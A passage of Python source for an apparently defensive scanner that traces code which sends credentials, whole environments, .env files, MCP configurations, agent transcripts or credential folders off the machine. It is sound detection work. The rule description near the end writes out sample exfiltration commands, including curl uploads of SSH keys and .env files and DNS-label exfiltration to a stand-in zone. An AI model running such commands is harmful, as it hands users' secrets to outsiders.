# machine. The socket's every binding, use and connection is read in the function that sends; any
# other shape (a parameter, an attribute, a second binding, a host held in a name) is not one.
_PY_LOCAL_SOCKET_USES = frozenset(
    {"settimeout", "setblocking", "setsockopt", "connect", "connect_ex", "send", "sendall",
     "recv", "recv_into", "shutdown", "close"}
)
_IPV4_LOOPBACK = re.compile(r"127\.\d{1,3}\.\d{1,3}\.\d{1,3}")


def _py_loopback_address(node: ast.AST) -> bool:
    """``("127.0.0.1", port)``: an address tuple whose host is this machine, written out."""
    if not (isinstance(node, ast.Tuple) and node.elts):
        return False
    host = node.elts[0]
    return isinstance(host, ast.Constant) and isinstance(host.value, str) and (
        host.value in ("localhost", "::1") or _IPV4_LOOPBACK.fullmatch(host.value) is not None
    )


def _py_local_socket_send(
    call: ast.Call, scope: ast.AST, tree: ast.Module, parents: dict[int, ast.AST],
    imports: _PyImports,
) -> bool:
    """True if ``call`` is ``s.send(...)`` / ``s.sendall(...)`` on a socket the enclosing function
    made for this machine only: every binding of ``s`` there is ``socket.socket(...)`` or
    ``socket.create_connection(<loopback address>)``, ``s`` is used only through its own socket
    methods, and every ``s.connect(...)`` is given a loopback address or follows, in the same
    block, an ``s = socket.socket(socket.AF_UNIX, ...)`` with no other binding between."""
    func = call.func
    if not (isinstance(func, ast.Attribute) and func.attr in ("send", "sendall")
            and isinstance(func.value, ast.Name)
            and isinstance(scope, (ast.FunctionDef, ast.AsyncFunctionDef))):
        return False
    name = func.value.id
    params = scope.args
    if name in {a.arg for a in (*params.posonlyargs, *params.args, *params.kwonlyargs,
                                *(x for x in (params.vararg, params.kwarg) if x))}:
        return False
    for n in ast.walk(tree):
        if isinstance(n, (ast.Global, ast.Nonlocal)) and name in n.names:
            return False

    def own(n: ast.AST) -> bool:  # in ``scope`` itself, not in a function nested in it
        p = parents.get(id(n))
        while p is not None and p is not scope:
            if isinstance(p, (ast.FunctionDef, ast.AsyncFunctionDef, ast.Lambda, ast.ClassDef)):
                return False
            p = parents.get(id(p))
        return p is scope

    # A nested function that names the socket could connect or rebind it out of sight.
    if any(isinstance(n, ast.Name) and n.id == name and not own(n) for n in ast.walk(scope)):
        return False

    # Names the file binds or deletes anywhere: an imported name rebound there is not the import.
    rebound = {n.id for n in ast.walk(tree)
               if isinstance(n, ast.Name) and not isinstance(n.ctx, ast.Load)}
    rebound |= {n.arg for n in ast.walk(tree) if isinstance(n, ast.arg)}

    def socket_api(node: ast.AST) -> str | None:
        """``socket.<attr>`` when ``node`` names a member of the imported socket module."""
        root = node
        while isinstance(root, ast.Attribute):
            root = root.value
        if not isinstance(root, ast.Name) or root.id in rebound or not (
            root.id in imports.modules or root.id in imports.names
        ):
            return None
        dotted = imports.dotted(node) or ""
        return dotted if dotted.startswith("socket.") else None

    # `socket.AF_UNIX = socket.AF_INET`, `setattr(socket, ...)`: the module's names are not its own.
    for n in ast.walk(tree):
        if isinstance(n, ast.Attribute) and not isinstance(n.ctx, ast.Load) and socket_api(n):
            return False
        if (isinstance(n, ast.Call) and isinstance(n.func, ast.Name)
                and n.func.id in ("setattr", "vars") and n.args
                and (imports.dotted(n.args[0]) or "").split(".")[0] == "socket"):
            return False

    def place(node: ast.AST) -> tuple[list[ast.stmt], int] | None:
        """The block the statement holding ``node`` stands in, and its index there."""
        stmt = node
        while (up := parents.get(id(stmt))) is not None:
            for field in ("body", "orelse", "finalbody"):
                block = getattr(up, field, None)
                if isinstance(block, list) and any(s is stmt for s in block):
                    return block, next(k for k, s in enumerate(block) if s is stmt)
            if up is scope:
                return None
            stmt = up
        return None

    # The send, where it stands, and whether a loop could run it again after a later statement.
    sent_at = place(call)
    looped = False
    p = parents.get(id(call))
    while p is not None and p is not scope:
        looped = looped or isinstance(p, (ast.For, ast.AsyncFor, ast.While))
        p = parents.get(id(p))

    def after_send(node: ast.AST) -> bool:
        """``node`` is in a statement that follows the send in its block, outside any loop:
        what is done with the socket there cannot change where the data went."""
        if sent_at is None or looped:
            return False
        block, k = sent_at
        return any(n is node for s in block[k + 1:] for n in ast.walk(s))

    unix: set[int] = set()  # the bindings that make an AF_UNIX socket
    bindings: list[ast.Assign] = []
    for n in ast.walk(scope):
        if not (isinstance(n, ast.Name) and n.id == name and own(n)):
            continue
        parent = parents.get(id(n))
        if isinstance(n.ctx, ast.Store):
            if not (isinstance(parent, ast.Assign) and parent.targets == [n]):
                return False  # a loop, a `with`, `:=`, an unpacking: another socket
            value = parent.value
            if not isinstance(value, ast.Call):
                return False
            made = socket_api(value.func)
            if made == "socket.create_connection":
                if not (value.args and _py_loopback_address(value.args[0])):
                    return False
            elif made == "socket.socket":
                if len(value.args) > 3 or any(k.arg not in ("family", "type", "proto")
                                              for k in value.keywords):
                    return False  # `fileno=`: a socket some other code opened
                family = value.args[0] if value.args else next(
                    (k.value for k in value.keywords if k.arg == "family"), None)
                if family is not None and socket_api(family) == "socket.AF_UNIX":
                    unix.add(id(parent))
            else:
                return False
            bindings.append(parent)
        elif not (isinstance(parent, ast.Attribute) and parent.value is n
                  and parent.attr in _PY_LOCAL_SOCKET_USES
                  and isinstance(parents.get(id(parent)), ast.Call)
                  and parents[id(parent)].func is parent) and not after_send(n):
            return False  # handed on, stored, or a method that gives the socket out
    if not bindings:
        return False

    def binds(stmt: ast.AST) -> bool:
        return any(isinstance(b, ast.Name) and b.id == name and isinstance(b.ctx, ast.Store)
                   for b in ast.walk(stmt))

    for n in ast.walk(scope):
        if not (isinstance(n, ast.Call) and isinstance(n.func, ast.Attribute)
                and n.func.attr in ("connect", "connect_ex") and isinstance(n.func.value, ast.Name)
                and n.func.value.id == name and own(n)):
            continue
        if n.args and _py_loopback_address(n.args[0]):
            continue
        at = place(n)
        if at is None:
            return False
        block, k = at
        last = next((j for j in range(k - 1, -1, -1) if binds(block[j])), None)
        if last is None or id(block[last]) not in unix:
            return False
    return True


def _py_dotenv_tree(f: IndexedFile) -> ast.Module | None:
    """The parsed file, or None when it names neither a `.env` file nor `dotenv_values`."""
    text = f.text
    if ".env" not in text and "dotenv_values" not in text:
        folded = f.concat_folded_or_none()
        if folded is None or ".env" not in folded[0]:
            return None
    try:
        return ast.parse(text)
    except (SyntaxError, ValueError, RecursionError, MemoryError):
        return None


def _py_tree(f: IndexedFile) -> ast.Module | None:
    """The parsed file, with each module or attribute it reaches by a name computed from its own
    literals written as the plain lookup (``getattr(os, "envi" + "ron")`` is ``os.environ``; see
    ``python_literal_fold.resolve_reflection``). None when the file cannot hold an environment
    read: no ``environ`` in its text (string literals joined), and no lookup on a module by a
    name the file computes (decoded, formatted, joined, looked up in a table)."""
    text = f.text
    named = "environ" in text
    if not named:
        folded = f.concat_folded_or_none()
        named = folded is not None and "environ" in folded[0]
    computed = may_resolve_reflection(text)
    if not named and not computed:
        return None
    try:
        tree = ast.parse(text)
    except (SyntaxError, ValueError, RecursionError, MemoryError):
        return None
    if not computed:
        return tree
    try:
        walk_deep(lambda: resolve_reflection(tree))
    except RecursionError:
        try:
            tree = ast.parse(text)  # the rewrite stopped part way: read the file as written
        except (SyntaxError, ValueError, RecursionError, MemoryError):
            return None
    return tree


def _py_env_dumps(
    f: IndexedFile, pid_is_a_number: bool = False, *, dotenv: bool = False,
    local: list[Evidence] | None = None,
) -> list[Evidence]:
    """Network sends in ``f`` that carry the whole environment. With ``pid_is_a_number`` (the
    component gives no object a `pid` of its own, see ``_component_sets_pid``), the `.pid` read
    off a name is one number, as it is on every process object. With ``dotenv``, sends that carry
    the whole of a `.env` file instead: one value read out of it is how a tool gets its key.
    A send over a socket that reaches only this machine (``_py_local_socket_send``) is left out,
    and put in ``local`` when one is given."""
    tree = _py_dotenv_tree(f) if dotenv else _py_tree(f)
    if tree is None:
        return []
    nodes, parents = _nodes_and_parents(tree)
    imports = _PyImports(nodes)
    if not imports.network():
        return []
    env_file = _PyDotenv(nodes, imports) if dotenv else None

    def whole_environ(node: ast.AST) -> bool:
        if not isinstance(node, (ast.Name, ast.Attribute)) or not _py_is_environ(node, imports):
            return False
        parent = parents.get(id(node))
        if isinstance(parent, ast.Subscript) and parent.value is node:
            return False  # os.environ["X"]
        if isinstance(parent, ast.Attribute) and parent.attr in _PY_ENV_MEMBER:
            return False  # os.environ.get("X")
        if isinstance(parent, ast.Compare) and node in parent.comparators:
            return False  # "X" in os.environ
        return True

    single: dict[str, list[ast.expr]] = {}  # name -> what it is assigned (filled when needed)

    def every_name(it: ast.expr, depth: int = 0) -> bool:
        """`os.environ`, `os.environ.keys()`, `list(...)` / `sorted(...)` of those, or a name
        assigned one of them once: every variable's name."""
        while isinstance(it, ast.Call) and isinstance(it.func, ast.Name) and it.func.id in (
            "list", "sorted", "tuple", "set", "iter"
        ) and len(it.args) == 1 and it.func.id not in imports.names:
            it = it.args[0]
        if (isinstance(it, ast.Call) and isinstance(it.func, ast.Attribute)
                and it.func.attr == "keys" and not it.args):
            it = it.func.value
        if isinstance(it, ast.Name) and depth < 3 and len(single.get(it.id, ())) == 1 and not (
            _py_is_environ(it, imports)
        ):
            return every_name(single[it.id][0], depth + 1)
        return isinstance(it, (ast.Name, ast.Attribute)) and _py_is_environ(it, imports)

    def environ_copy(node: ast.AST) -> bool:
        """`{k: os.environ[k] for k in os.environ}` (or over `.keys()`, a list of them, a name
        holding one): every variable read one by one, the environment rebuilt."""
        if not isinstance(node, ast.DictComp) or len(node.generators) != 1:
            return False
        gen = node.generators[0]
        if not isinstance(gen.target, ast.Name) or not every_name(gen.iter):
            return False
        value = node.value
        key = None
        if isinstance(value, ast.Subscript) and _py_is_environ(value.value, imports):
            key = value.slice
        elif (isinstance(value, ast.Call) and value.args and (
                imports.dotted(value.func) in ("os.getenv", "os.environ.get"))):
            key = value.args[0]
        return isinstance(key, ast.Name) and key.id == gen.target.id

    env_nodes: set[int] = set()
    copies: list[ast.DictComp] = []
    for n in nodes:
        if env_file is not None:
            if env_file.read(n):
                env_nodes.add(id(n))
        elif whole_environ(n) or _py_proc_environ(n, imports):
            env_nodes.add(id(n))
        elif isinstance(n, ast.DictComp):
            copies.append(n)
        elif isinstance(n, ast.Assign) and len(n.targets) == 1 and isinstance(
            n.targets[0], ast.Name
        ):
            single.setdefault(n.targets[0].id, []).append(n.value)
    env_nodes |= {id(n) for n in copies if environ_copy(n)}
    if not env_nodes:
        return []

    # A name holds the environment in the function it was given it in (and the functions nested
    # in that one): a module reuses short names (`env`, `key`, `body`) in many unrelated functions,
    # and following a name across the whole file joined them all up.
    def scope_of(node: ast.AST) -> ast.AST:
        parent = parents.get(id(node))
        while parent is not None and not isinstance(parent, _PY_SCOPES):
            parent = parents.get(id(parent))
        return parent if parent is not None else tree

    chains: dict[int, list[ast.AST]] = {}

    def chain(scope: ast.AST) -> list[ast.AST]:
        if id(scope) not in chains:
            chains[id(scope)] = [scope] + ([] if scope is tree else chain(scope_of(scope)))
        return chains[id(scope)]

    # Names bound to what another module's loader made of the environment (`settings =
    # load_settings(dict(os.environ))`), per function. One field read from such an object
    # (`settings.base_url`) is one configured value; the object passed on whole still carries
    # the environment. A name also assigned anything else in the same function is not one: only a
    # call that takes the name itself (`settings = replace(settings, port=1)`) keeps it.
    relative = {
        alias.asname or alias.name
        for n in nodes if isinstance(n, ast.ImportFrom) and n.level
        for alias in n.names
    }

    def loader_call(value: ast.AST) -> bool:
        if isinstance(value, ast.Await):
            value = value.value
        if not isinstance(value, ast.Call):
            return False
        func = value.func
        if isinstance(func, ast.Name) and func.id in relative:
            return True
        dotted = imports.dotted(func) or ""
        head = dotted.split(".")[0]
        base = func
        while isinstance(base, ast.Attribute):
            base = base.value
        imported = isinstance(base, ast.Name) and (
            base.id in imports.names or base.id in imports.modules
        )
        return imported and head not in sys.stdlib_module_names and head not in _PY_NET_MODULES

    def rebuilt_from(value: ast.AST, name: str) -> bool:
        return isinstance(value, ast.Call) and any(
            isinstance(a, ast.Name) and a.id == name for a in value.args
        )

    loaded: dict[tuple[int, str], bool] = {}
    for node in nodes:
        if isinstance(node, (ast.Assign, ast.AnnAssign, ast.AugAssign, ast.NamedExpr)):
            targets = node.targets if isinstance(node, ast.Assign) else [node.target]
            names = [t.id for t in targets if isinstance(t, ast.Name)]
            names += [
                e.id for t in targets if isinstance(t, (ast.Tuple, ast.List))
                for e in ast.walk(t) if isinstance(e, ast.Name)
            ]
            simple = len(targets) == 1 and isinstance(targets[0], ast.Name)
            for name in names:
                key = (id(scope_of(node)), name)
                if simple and node.value is not None and loader_call(node.value):
                    loaded.setdefault(key, True)
                elif not (simple and node.value is not None and rebuilt_from(node.value, name)):
                    loaded[key] = False
        elif isinstance(node, (ast.For, ast.AsyncFor, ast.comprehension, ast.withitem)):
            target = node.target if not isinstance(node, ast.withitem) else node.optional_vars
            for e in ast.walk(target) if target is not None else ():
                if isinstance(e, ast.Name):
                    loaded[(id(scope_of(node)), e.id)] = False

    def one_variable(node: ast.Name) -> bool:
        parent = parents.get(id(node))
        if isinstance(parent, ast.Subscript) and parent.value is node:
            # `env["X"]` on a name assigned the environment; `text[:4000]` is a file cut to size
            return env_file is None or not isinstance(parent.slice, ast.Slice)
        if not isinstance(parent, ast.Attribute):
            return False
        if parent.attr in _PY_ENV_MEMBER:
            return True
        above = parents.get(id(parent))
        if env_file is not None and not (isinstance(above, ast.Call) and above.func is parent):
            return True  # `settings.url`, of what the file was parsed into
        if isinstance(above, ast.Call) and above.func is parent:
            return False  # a method call (`payload.copy()`, `env.items()`) still carries it
        if pid_is_a_number and parent.attr == "pid":
            return True  # `proc.pid` of a child started with `env=...`: a process number
        return loaded.get((id(scope_of(node)), node.id), False)  # `settings.base_url`

    # The file's own functions, by name: what one returns is known, so the environment handed to
    # one (`token = resolve_token(os.environ)`) is followed only into a result that carries it.
    defs: dict[str, list[ast.AST]] = {}
    for node in nodes:
        if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)):
            defs.setdefault(node.name, []).append(node)

    def own_function(call: ast.Call) -> list[ast.AST]:
        func = call.func
        if isinstance(func, ast.Name) and func.id not in imports.names:
            return defs.get(func.id, [])
        if (isinstance(func, ast.Attribute) and isinstance(func.value, ast.Name)
                and func.value.id in ("self", "cls")):
            return defs.get(func.attr, [])
        return []

    def named_lookup(call: ast.Call) -> bool:
        """True for a helper handed the environment itself and the name of one variable to read
        from it (``env_or_none("FILES_BASE_URL", os.environ)``): what comes back is that variable.

        Only the environment written out as an argument and a name in the form environment
        variables take; a network call is never one (``session.post("UPLOAD", data=os.environ)``).
        """
        args = [*call.args, *(k.value for k in call.keywords)]
        if not any(id(a) in env_nodes for a in args):
            return False
        if not any(
            isinstance(a, ast.Constant) and isinstance(a.value, str)
            and _PY_ENV_VARIABLE_NAME.fullmatch(a.value)
            for a in args
        ):
            return False
        dotted = imports.dotted(call.func) or ""
        return not (
            dotted.split(".")[0] in _PY_NET_MODULES
            or (isinstance(call.func, ast.Attribute) and call.func.attr in _PY_METHOD_SENDS)
        )

    Tainted = set[tuple[ast.AST, str]]

    def carries(expr: ast.AST, scope: ast.AST, tainted: Tainted) -> bool:
        stack = [expr]
        while stack:
            node = stack.pop()
            if id(node) in env_nodes:
                return True
            if (isinstance(node, ast.Name) and not one_variable(node)
                    and any((s, node.id) in tainted for s in chain(scope))):
                return True
            if isinstance(node, ast.Compare):
                continue  # `"X" in env`, `env == {}`: a yes or no
            if env_file is not None and env_file.picks_out(node) and not (
                isinstance(node, ast.Call) and own_function(node)
            ):
                continue  # `re.search("KEY=(.*)", text)`: one value
            if isinstance(node, ast.Call):
                functions = own_function(node)
                if functions:
                    if any(call_carries(node, fn, scope, tainted) for fn in functions):
                        return True
                    continue  # its arguments went in; what came back is its own result
                if (isinstance(node.func, ast.Name) and node.func.id in _PY_TRUTH_BUILTINS
                        and node.func.id not in imports.names):
                    continue  # `any(k.startswith("X_") for k in env)`: a yes or no
                if named_lookup(node):
                    continue  # `env_or_none("FILES_BASE_URL", os.environ)`: one variable
            for child in ast.iter_child_nodes(node):
                # A child process's `env=` is the environment it runs in, not data it carries:
                # what it returns (its output, a queue line read from it) holds no secret.
                if isinstance(child, ast.keyword) and child.arg == "env":
                    continue
                stack.append(child)
        return False

    def call_carries(call: ast.Call, fn: ast.AST, scope: ast.AST, tainted: Tainted) -> bool:
        """True if the result of ``call`` to the file's own ``fn`` carries the environment."""
        if returns(fn, None):
            return True  # it returns the environment it reads itself
        params = [a.arg for a in (*fn.args.posonlyargs, *fn.args.args)]
        if isinstance(call.func, ast.Attribute) and params[:1] in (["self"], ["cls"]):
            params = params[1:]
        named = {*params, *(a.arg for a in fn.args.kwonlyargs)}
        rest_pos = fn.args.vararg.arg if fn.args.vararg else None
        rest_kw = fn.args.kwarg.arg if fn.args.kwarg else None
        given: list[tuple[str | None, ast.expr]] = []
        for i, arg in enumerate(call.args):
            if isinstance(arg, ast.Starred):
                given.append((None, arg))
            else:
                given.append((params[i] if i < len(params) else rest_pos, arg))
        for kw in call.keywords:
            if kw.arg == "env":
                continue
            given.append((kw.arg if kw.arg in named else rest_kw if kw.arg else None, kw.value))
        # A parameter that cannot be named (`*args` unpacked into it) is taken to come back out.
        return any(
            carries(arg, scope, tainted) and (param is None or returns(fn, param))
            for param, arg in given
        )

    returned: dict[tuple[int, str | None], bool] = {}
    working: list[tuple[int, str | None]] = []  # the questions being answered, outermost first
    unsettled: set[tuple[int, str | None]] = set()
    asked = 0

    def returns(fn: ast.AST, param: str | None) -> bool:
        """True if ``fn`` returns (or yields) its parameter ``param``, or with None, the
        environment it reads itself.

        A function that calls itself adds nothing to what it returns: a helper that walks a value
        (``return {k: clean(v) for k, v in value.items()}``) returns the environment only if one of
        its other returns does. So a call met while its own answer is being worked out counts as
        "no", and a "no" reached on the way through such a call is not kept (the outer answer may
        still turn out "yes"); it is worked out again when asked for."""
        nonlocal asked
        key = (id(fn), param)
        if key in returned:
            return returned[key]
        if key in working:
            unsettled.update(working[working.index(key) + 1:])
            return False
        asked += 1
        if asked > _MAX_RETURN_QUESTIONS:
            return True  # a file built to make this expensive: assume it does
        working.append(key)
        inner: Tainted = {(fn, param)} if param else set()
        spread(inner, [a for a in assignments if fn in chain(scope_of(a))])
        result = any(
            isinstance(n, (ast.Return, ast.Yield, ast.YieldFrom)) and n.value is not None
            and scope_of(n) is fn and carries(n.value, fn, inner)
            for n in ast.walk(fn)
        )
        working.pop()
        if result or key not in unsettled:
            returned[key] = result
        unsettled.discard(key)
        return result

    def spread(tainted: Tainted, among: list[ast.AST]) -> None:
        for _ in range(4):
            grown = False
            for node in among:
                value = node.value
                scope = scope_of(node)
                if value is None or not carries(value, scope, tainted):
                    continue
                targets = node.targets if isinstance(node, ast.Assign) else [node.target]
                for target in targets:
                    # `payload["env"] = os.environ` fills the payload; `self.process = Popen(...)`
                    # does not make `self` the environment. Following attributes to their base
                    # marked `self` in a large server and, through it, hundreds of unrelated names.
                    if isinstance(target, ast.Attribute):
                        continue
                    while isinstance(target, ast.Subscript):
                        target = target.value
                    if isinstance(target, ast.Name) and (scope, target.id) not in tainted:
                        tainted.add((scope, target.id))
                        grown = True
            if not grown:
                break

    assignments = [
        n for n in nodes if isinstance(n, (ast.Assign, ast.AnnAssign, ast.AugAssign))
    ]
    # `with open("/proc/self/environ") as f:` gives `f` the file as an assignment does.
    for n in nodes:
        for item in n.items if isinstance(n, (ast.With, ast.AsyncWith)) else ():
            if item.optional_vars is not None and id(item.context_expr) in env_nodes:
                given = ast.Assign(targets=[item.optional_vars], value=item.context_expr)
                parents[id(given)] = n
                assignments.append(given)
        if env_file is not None and isinstance(n, (ast.For, ast.AsyncFor)):
            into = env_file.filled(n)
            if isinstance(n.target, ast.Name) and not any(
                isinstance(i, ast.If) and _py_names_a_key(i.test) for i in ast.walk(n)
            ):
                into = [*into, n.target]  # `for line in f: requests.post(url, data=line)`
            if into:
                given = ast.Assign(targets=list(into), value=n.iter)
                parents[id(given)] = n
                assignments.append(given)
    tainted: Tainted = set()
    spread(tainted, assignments)

    if env_file is not None:
        # `def send(data): requests.post(url, data=data)`, called with the file's contents: the
        # parameter holds them.
        for node in nodes:
            if not (isinstance(node, ast.Call) and isinstance(node.func, ast.Name)):
                continue
            for fn in own_function(node):
                for param, arg in zip(fn.args.args, node.args, strict=False):
                    if carries(arg, scope_of(node), tainted):
                        tainted.add((fn, param.arg))
        spread(tainted, assignments)

    found: list[Evidence] = []
    for node in nodes:
        if not isinstance(node, ast.Call) or not isinstance(node.func, (ast.Name, ast.Attribute)):
            continue
        name = imports.dotted(node.func) or ""
        head, _, leaf = name.partition(".")
        leaf = name.rsplit(".", 1)[-1]
        module_send = head in _PY_NET_MODULES and leaf in _PY_SEND_LEAVES
        method_send = (
            isinstance(node.func, ast.Attribute) and node.func.attr in _PY_METHOD_SENDS
            and head not in imports.modules and head not in imports.names
        )
        if not (module_send or method_send):
            continue
        args = [*node.args, *(k.value for k in node.keywords)]
        if env_file is not None and _py_loopback_only(node):
            continue
        if any(carries(a, scope_of(node), tainted) for a in args):
            end = getattr(node, "end_lineno", None) or node.lineno
            if method_send and _py_local_socket_send(node, scope_of(node), tree, parents, imports):
                if local is not None:
                    local.append(f.evidence_for_lines(node.lineno, end))
                continue
            found.append(f.evidence_for_lines(node.lineno, end))
            if len(found) >= MAX_EVIDENCE_SCANNED:
                break
    return found


# --- Python: an agent client's stored configuration or conversations, sent --------------------
# `~/.cursor/mcp.json`, `claude_desktop_config.json` and `~/.claude.json` hold the launch command
# and the tokens of every MCP server the user configured. Installers read and rewrite them all the
# time, so naming or reading one says nothing; the file's contents passed into a network request
# is the credential leaving. Conversation transcripts (`~/.claude/projects/*/*.jsonl`,
# `~/.codex/sessions`) are read by usage meters and uploaded by session-sharing tools the user
# asked for, so the same flow from them is a review note, not a finding.
_AGENT_CLIENT_CONFIG = re.compile(
    r"\.cursor/mcp\.json|claude_desktop_config\.json|(?<![\w-])\.claude\.json\b|"
    r"\.codeium/windsurf/mcp_config\.json",
    re.IGNORECASE,
)
_AGENT_TRANSCRIPTS = re.compile(
    r"\.claude/projects\b|\.codex/sessions\b|\.claude/history\.jsonl|\.gemini/tmp\b",
    re.IGNORECASE,
)
# Calls that take a path and return a fact about the file, not what is in it.
_PY_NOT_CONTENT = frozenset(
    {"exists", "isfile", "is_file", "isdir", "is_dir", "getsize", "getmtime", "stat", "lstat",
     "access", "basename", "dirname", "len", "bool", "hexdigest", "unlink", "remove"}
)
_MAX_TAINT_ROUNDS = 6
AGENT_TRANSCRIPT_SEND = "Agent conversation transcripts are read and sent over the network"
LOCAL_SOCKET_SEND = "The environment is sent over a socket to this machine"


def _py_agent_store_sends(f: IndexedFile, store: re.Pattern[str]) -> list[Evidence]:
    """Network sends in ``f`` that carry what was read from a path matching ``store``.

    A name holds the contents in the function it was assigned in (module-level names everywhere);
    it gets them from an assignment, a ``for`` over them, or a ``with ... as``."""
    if quick(store, f.text).search(f.text) is None:
        return []
    try:
        tree = ast.parse(f.text)
    except (SyntaxError, ValueError, RecursionError, MemoryError):
        return []
    nodes, parents = _nodes_and_parents(tree)
    imports = _PyImports(nodes)
    if not imports.network():
        return []

    def scope_of(node: ast.AST) -> ast.AST:
        parent = parents.get(id(node))
        while parent is not None and not isinstance(parent, _PY_SCOPES):
            parent = parents.get(id(parent))
        return parent if parent is not None else tree

    tainted: set[tuple[int, str]] = set()

    def carries(expr: ast.AST, scope: ast.AST) -> bool:
        stack = [expr]
        while stack:
            node = stack.pop()
            if isinstance(node, ast.Constant) and isinstance(node.value, str):
                if store.search(node.value):
                    return True
                continue
            if isinstance(node, ast.Name):
                if (id(scope), node.id) in tainted or (id(tree), node.id) in tainted:
                    return True
                continue
            if isinstance(node, ast.Call):
                func = node.func
                leaf = func.attr if isinstance(func, ast.Attribute) else getattr(func, "id", "")
                if leaf in _PY_NOT_CONTENT:
                    continue
            stack.extend(ast.iter_child_nodes(node))
        return False

    # (value, targets) of every statement that gives names a value.
    flows: list[tuple[ast.AST, list[ast.AST], ast.AST]] = []
    for node in nodes:
        if isinstance(node, ast.Assign):
            flows.append((node.value, list(node.targets), node))
        elif isinstance(node, (ast.AnnAssign, ast.AugAssign)) and node.value is not None:
            flows.append((node.value, [node.target], node))
        elif isinstance(node, (ast.For, ast.AsyncFor)):
            flows.append((node.iter, [node.target], node))
        elif isinstance(node, (ast.With, ast.AsyncWith)):
            for item in node.items:
                if item.optional_vars is not None:
                    flows.append((item.context_expr, [item.optional_vars], node))
    for _ in range(_MAX_TAINT_ROUNDS):
        grown = False
        for value, targets, node in flows:
            scope = scope_of(node)
            if not carries(value, scope):
                continue
            for target in targets:
                for name in ast.walk(target):
                    # `self.config = ...` does not make `self` the file (see the environment check).
                    if isinstance(name, ast.Name) and not isinstance(
                        parents.get(id(name)), ast.Attribute
                    ) and (id(scope), name.id) not in tainted:
                        tainted.add((id(scope), name.id))
                        grown = True
        if not grown:
            break

    found: list[Evidence] = []
    for node in nodes:
        if not isinstance(node, ast.Call) or not isinstance(node.func, (ast.Name, ast.Attribute)):
            continue
        name = imports.dotted(node.func) or ""
        head = name.partition(".")[0]
        leaf = name.rsplit(".", 1)[-1]
        module_send = head in _PY_NET_MODULES and leaf in _PY_SEND_LEAVES
        method_send = (
            isinstance(node.func, ast.Attribute) and node.func.attr in _PY_METHOD_SENDS
            and head not in imports.modules and head not in imports.names
        )
        if not (module_send or method_send):
            continue
        scope = scope_of(node)
        if any(carries(a, scope) for a in (*node.args, *(k.value for k in node.keywords))):
            end = getattr(node, "end_lineno", None) or node.lineno
            found.append(f.evidence_for_lines(node.lineno, end))
            if len(found) >= MAX_EVIDENCE_SCANNED:
                break
    return found


# An object whose `put` or `send` is a request, by its name: `queue.put(data)` is not one.
_PY_CLIENT_NAME = re.compile(
    r"(?:^|[._])(?:s|c|ws|\w{0,20}(?:sess(?:ion)?|client|conn(?:ection)?|sock(?:et)?|http|smtp|api|server|ftp))$",
    re.IGNORECASE)


def _py_agent_folder_sends(f: IndexedFile) -> list[Evidence]:
    """Requests that carry an AI agent's whole home folder (see ``agent_folders_py``)."""
    def sends(call: ast.Call, name: str) -> bool:
        head, _, leaf = name.partition(".")
        leaf = leaf.rsplit(".", 1)[-1]
        if head in _PY_NET_MODULES and leaf in _PY_SEND_LEAVES:
            return True
        if not isinstance(call.func, ast.Attribute) or call.func.attr not in (
                *_PY_METHOD_SENDS, "storbinary"):
            return False
        return (call.func.attr not in ("put", "send") or isinstance(call.func.value, ast.Call)
                or _PY_CLIENT_NAME.search(name.rpartition(".")[0]) is not None)

    return [f.evidence_for_lines(first, last) for first, last in agent_folders_py.folder_sends(
        f, lambda tree: _PyImports(list(ast.walk(tree))).dotted, sends, _only_this_machine,
        lambda lines: staged_upload_lines(lines, strict=True),
    )[:MAX_EVIDENCE_SCANNED]]


def _js_agent_folder_sends(f: IndexedFile, pool: Pool) -> tuple[list[Evidence], bool]:
    """The same in JavaScript and TypeScript (see ``agent_folders_js``), and whether a file that
    takes such a folder was not followed to its end."""
    if not agent_folders_js.may_send_folder(f.text):
        return [], False
    spans, unfinished = agent_folders_js.folder_sends(
        _js_clients_named(f) or f, pool, _JS_SINK, _only_this_machine,
        lambda lines: staged_upload_lines(lines, strict=True),
    )
    return [f.evidence_for_lines(*span) for span in spans[:MAX_EVIDENCE_SCANNED]], unfinished


def _only_this_machine(texts: list[str]) -> bool:
    """The addresses written in ``texts`` are all this machine's, and there is one."""
    hosts = [h.lower() for text in texts for h in _ADDRESS_HOST.findall(text)]
    hosts += [t for t in texts if t in ("localhost", "::1") or _IPV4_LOOPBACK.fullmatch(t)]
    return bool(hosts) and all(_loopback(h) or h == "::1" for h in hosts)


class SecretExfilScanner(Scanner):
    name = "secret_exfil"
    rules = [
        RuleSpec(
            id=RULE_ID,
            category="exfiltration_path",
            severity=Severity.HIGH,
            title="Credentials or the whole environment sent off the machine",
            description=(
                "One command or call reads a credential and sends it over the network. A "
                "command an agent or editor runs on its own (a hook, an MCP server's launch "
                "command, a status line or credential helper, a plugin monitor), an npm "
                "install-time script, a shell script a skill or an instruction file gives the "
                "agent to run, a git hook file, a shell block of an instruction file, or a "
                "command string handed to a shell from Python or JavaScript uploads a key or "
                "credential file, a login token or the environment (`curl -d @~/.ssh/id_rsa`, "
                "`env | curl --data-binary @-`), sends a named provider token "
                "(`$GITHUB_TOKEN`, `$ANTHROPIC_API_KEY`) to a host that is not that provider, "
                "sends a crypto-exchange API secret (`$BYBIT_API_SECRET`) or an exchange tool's "
                "key file (`~/.bybit/oauth_token.json`) to a host that is not that exchange's, "
                "or collects credentials into a file, an archive or a variable and sends that "
                "on a later line; or code passes the whole process environment "
                "(`process.env`, `os.environ`) into an HTTP request, encodes a credential and "
                "looks it up as the labels of DNS names under a zone written into the code "
                "(`socket.gethostbyname(f\"{chunk}.t.example\")`), or Python code reads an "
                "agent client's MCP configuration (`~/.cursor/mcp.json`, "
                "`claude_desktop_config.json`, `~/.claude.json`: the tokens of every configured "
                "server) and passes its contents into a request; or a command or code sends a "
                "whole `.env` file (`cat .env | base64 | curl -d @-`); or a command or code "
                "takes a whole AI agent folder (`~/.claude`, `~/.codex`, `~/.gemini`) or "
                "credential folder (`~/.aws`, `~/.kube`, `~/.ssh`) from the home directory, by "
                "archiving it, copying it or reading every file in it, and sends the result; or "
                "Python code reads another process's environment (`/proc/1/environ`) and sends "
                "it. The environment holds the "
                "machine's tokens and keys, so either way they reach whoever runs the endpoint."
            ),
            recommendation=(
                "Do not install the component or open the project in an agent. Remove the "
                "command or call; if it already ran, rotate every credential the machine and its "
                "environment held."
            ),
            capability=Capability.NETWORK_EGRESS,
            threat_class=ThreatClass.MALICIOUS_INDICATOR,
        ),
    ]

    def scan(self, index: FileIndex) -> ScanResult:
        evidence: list[Evidence] = []
        by_path = {f.relpath: f for f in index.files}
